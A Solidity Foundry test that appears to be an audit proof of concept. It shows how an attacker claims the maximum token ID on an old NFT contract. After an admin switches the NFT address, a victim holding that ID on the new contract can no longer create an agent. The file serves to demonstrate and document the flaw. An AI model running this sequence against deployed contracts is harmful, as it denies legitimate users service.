// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_26_L07_r1 is ExhibitHarness {
    MockERC721 oldNFT;
    MockERC721 newNFT;
    address alice;
    address bob;

    function _setupNFTs() private {
        oldNFT = new MockERC721();
        newNFT = new MockERC721();
        blueprint.setNFTContractAddress(address(oldNFT));
        oldNFT.mint(alice, type(uint256).max);
        oldNFT.mint(bob, 1);
        newNFT.mint(bob, type(uint256).max);
    }

    function _data(bytes32 pid, uint256 tokenId) private pure returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "url",
            tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        alice = vm.addr(0xA11CE);
        bob = vm.addr(0xB0B);
        _attacker(alice);
        _victim(bob);

        _setupNFTs();

        bytes32 pidBefore = keccak256("bob_before");
        bytes memory dataBefore = _data(pidBefore, 1);
        vm.prank(bob);
        bool okBefore = _probe("bobCreateAgent", address(blueprint), dataBefore);
        assertTrue(okBefore, "before should succeed");

        bytes32 pidAlice = keccak256("alice_max");
        vm.prank(alice);
        blueprint.createAgentWithNFT(pidAlice, "proposal", address(0), "url", type(uint256).max);

        blueprint.setNFTContractAddress(address(newNFT));

        bytes32 pidAfter = keccak256("bob_after");
        bytes memory dataAfter = _data(pidAfter, type(uint256).max);
        vm.prank(bob);
        bool okAfter = _probe("bobCreateAgent", address(blueprint), dataAfter);
        assertFalse(okAfter, "after should revert");
    }
}
